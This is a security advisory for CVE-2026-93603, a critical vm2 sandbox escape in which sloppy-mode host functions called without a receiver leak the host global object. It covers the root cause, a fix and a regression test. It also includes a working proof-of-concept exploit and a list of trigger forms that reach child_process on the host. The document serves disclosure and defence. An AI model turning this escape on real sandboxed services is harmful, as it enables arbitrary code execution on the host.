---
id: "ghsa-j89j-5m6r-cr2q"
title: "GHSA-j89j-5m6r-cr2q: vm2: Sandbox escape to host RCE via nullish this-receiver on non-strict host function"
aliases:
  - "GHSA-j89j-5m6r-cr2q"
  - "CVE-2026-93603"
order: 79738777
ghsa:
  id: "GHSA-j89j-5m6r-cr2q"
  severity: "CRITICAL"
  published: "2026-12-22T18:36:06Z"
  modified: "2026-12-22T18:36:07Z"
  ecosystems:
    - "npm"
  packages:
    - "vm2"
  cwes:
    - "CWE-913"
    - "CWE-94"
---

# GHSA-j89j-5m6r-cr2q: vm2: Sandbox escape to host RCE via nullish this-receiver on non-strict host function

| Field | Value |
| --- | --- |
| Advisory | GHSA-j89j-5m6r-cr2q |
| Aliases | CVE-2026-93603 |
| GitHub severity | CRITICAL |
| CVSS_V3 | `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H` |
| Weaknesses | [CWE-913](https://cwe.mitre.org/data/definitions/913.html), [CWE-94](https://cwe.mitre.org/data/definitions/94.html) |
| Published | 2026-12-22T18:36:06Z |
| Modified | 2026-12-22T18:36:07Z |
| Reviewed by GitHub | 2026-12-22T18:36:06Z |
| Published by NVD | null |
| GitHub reviewed | true |
| OSV schema | 1.4.0 |

## Affected packages

Ranges list OSV events: a version is affected from each "introduced" version up to (not including) the next "fixed" version, or through "last_affected".

| Ecosystem | Package | Affected ranges | Last known affected |
| --- | --- | --- | --- |
| npm | vm2 | introduced 0, fixed 3.12.1 | \<= 3.12.0 |

## Details

**Affected:** vm2 3.11.8 (fork), Node.js 26
**Impact:** Full host code execution from sandboxed script
**Requires:** the embedder exposes a non-strict (sloppy-mode) host function to the sandbox

#### Summary

If the host exposes an ordinary function into the sandbox and sandboxed code calls it without a receiver, V8 binds `this` to the host's global object. vm2 passes that global straight back, so the sandbox can read `this.process` and run arbitrary commands on the host.

Exposing functions is vm2's normal use case, so this breaks the sandbox's core guarantee.

#### Root cause

`lib/bridge.js`, the `apply` trap on `BaseHandler`:

```js
context = otherFromThis(context);              // ~L2273: nullish stays nullish
...
ret = otherReflectApply(object, context, args); // ~L2299: host fn invoked with this = undefined
```

`otherFromThis` / `thisFromOtherWithFactory` have no case for `undefined` (~L3221), so a missing sandbox receiver reaches the host call as `undefined`.

For a **non-strict** function, V8's OrdinaryCallBindThis then substitutes the host realm's global object for `this`. The return value is wrapped and handed back, giving the sandbox a live proxy of the host global.

Strict-mode and ESM functions are unaffected — their `this` stays `undefined`.

#### Proof of concept

`poc.js`:

```js
const { VM } = require('..');
const sandbox = { greet: function () { return this; } };
const out = new VM({ sandbox }).run(`
  const hostGlobal = greet();
  hostGlobal.process.getBuiltinModule('child_process').execSync('id').toString();
`);
console.log(out.trim());
```

```
$ node pentest/poc.js
uid=501(raj) gid=20(staff) groups=20(staff),...
```

The command runs on the host.

#### Trigger shapes

Any call that leaves the receiver nullish leaks the global:

```js
greet()                          // bare call
const g = obj.method; g()        // detached method
greet.call()                     // no receiver
greet.apply(undefined, [])
Reflect.apply(greet, undefined, [])
greet.bind()()
(0, greet)()
```

A normal method call (`obj.method()`) keeps its receiver and is safe.

#### Fix

In the `apply` trap, when the call comes from the sandbox and the receiver is nullish, pass a cached host-realm null-prototype object instead of `undefined`, so the host function never sees the real global. Peel one layer of `call` / `apply` / `bind` / `Reflect.apply` first, matching the existing indirection handling in the same trap. As defense in depth, capture the host global at bridge init and refuse to wrap it on the way out.

Regression test: `pentest/regression-this-receiver.test.js` (fails before the fix, passes after).

##### regression-this-receiver.test.js

```js
// Regression for F1: non-strict host-fn nullish-receiver host-global leak.
// NOTE: host helper fns MUST be non-strict (sloppy CJS). Strict/ESM host fns are safe.
// Standalone: `node pentest/regression-this-receiver.test.js` -> FAILS on vulnerable tree, PASSES after fix.
const assert = require('assert');
const {VM, NodeVM} = require('/Users/raj/vm2');
const {helper, api} = require('./sloppy-helpers');   // sloppy-mode host functions

const forms = [
  ['bare call',        'helper()'],
  ['detached method',  '(function(){var m=api.m; return m();})()'],
  ['Function#call',    'helper.call()'],
  ['Function#apply',   'helper.apply(undefined,[])'],
  ['Reflect.apply',    'Reflect.apply(helper,undefined,[])'],
  ['Function#bind',    'helper.bind()()'],
  ['comma expr',       '(0,helper)()'],
];
const probe = (expr)=>`(function(){ var g=${expr};
  try{ return !!(g && g.process && g.process.getBuiltinModule); }catch(e){ return false; } })()`;

let fails=0;
function check(label, run){
  for (const [name, expr] of forms){
    let leaked; try{ leaked = run(probe(expr)); }catch(e){ leaked='THREW:'+e.message.slice(0,40); }
    const ok = leaked === false;
    if(!ok){ fails++; console.log(`  [LEAK] ${label} / ${name} -> ${leaked}`); }
  }
  console.log(ok(label));
  function ok(l){ return `${l}: ${forms.length} forms checked`; }
}
check('VM',     (c)=>new VM({sandbox:{helper,api}}).run(c));
check('NodeVM', (c)=>new NodeVM({sandbox:{helper,api}}).run('module.exports='+c,'x.js'));
console.log(fails===0 ? 'ALL PASS (fixed)' : `VULNERABLE: ${fails} leak(s)`);
process.exit(fails===0?0:1);
```


##### PoC

```js
// vm2 sandbox escape -> host RCE (v3.11.8, Node 26)
// A sloppy-mode host function exposed to the sandbox leaks the host global
// through its `this` when called with no receiver.
//
//   node pentest/poc.js

const { VM } = require('..');

// Whatever the embedder exposes. Any ordinary (non-strict) function will do;
// this one just hands back `this`, like a thousand builder/fluent helpers.
const sandbox = {
  greet: function () { return this; }
};

const escape = new VM({ sandbox }).run(`
  const hostGlobal = greet();                 // called bare -> this === host global
  const cp = hostGlobal.process.getBuiltinModule('child_process');
  cp.execSync('id').toString();
`);

console.log(escape.trim());                    // -> uid=... from the HOST, not the sandbox
```

## References

- WEB: <https://github.com/patriksimek/vm2/security/advisories/GHSA-j89j-5m6r-cr2q>
- ADVISORY: <https://nvd.nist.gov/vuln/detail/CVE-2026-93603>
- WEB: <https://github.com/patriksimek/vm2/commit/3d701a5bb592783da4418b24f1b2b00180b60db5>
- PACKAGE: <https://github.com/patriksimek/vm2>
- WEB: <https://github.com/patriksimek/vm2/blob/v3.12.0/lib/bridge.js#L2272-L2299>
- WEB: <https://github.com/patriksimek/vm2/releases/tag/v3.12.1>
- WEB: <https://www.vulncheck.com/advisories/vm2-before-3.12.1-sandbox-escape-rce-via-non-strict-host-function>
